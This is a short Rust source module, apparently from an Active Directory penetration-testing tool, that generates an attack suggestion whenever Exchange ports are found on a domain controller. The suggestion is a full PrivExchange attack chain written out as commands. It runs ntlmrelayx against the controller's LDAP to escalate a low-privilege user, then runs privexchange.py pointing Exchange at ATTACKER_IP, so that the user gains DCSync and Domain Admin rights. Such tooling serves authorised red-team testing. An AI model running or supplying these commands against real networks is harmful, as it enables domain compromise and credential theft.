use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Exchange / PrivExchange attack (if 443 + SMTP open on DC)
    let has_exchange = crate::args::PortConfig::has_exchange(&result.ports);
    if has_exchange {
        suggestions.push(AttackSuggestion {
            id:       "privexchange",
            title:    "Exchange detected - PrivExchange / NTLM relay to LDAP",
            severity: "CRITICAL",
            tool:     "PrivExchange.py + ntlmrelayx",
            command:  format!(
                "# Step 1: Relay NTLM auth to LDAP (adds your user to DA)\nntlmrelayx.py -t ldap://{dc} --escalate-user lowpriv_user\n\
                # Step 2: Trigger Exchange to authenticate\npython3 privexchange.py -ah ATTACKER_IP -u lowpriv_user -p pass -d {domain} {dc}\n\
                # Result: lowpriv_user gains DCSync / DA rights via LDAP relay",
                dc = dc, domain = domain
            ),
            why:      "Exchange server detected (443+25 open) - Exchange servers have high AD privileges, coercible to relay".into(),
        });
    }
}
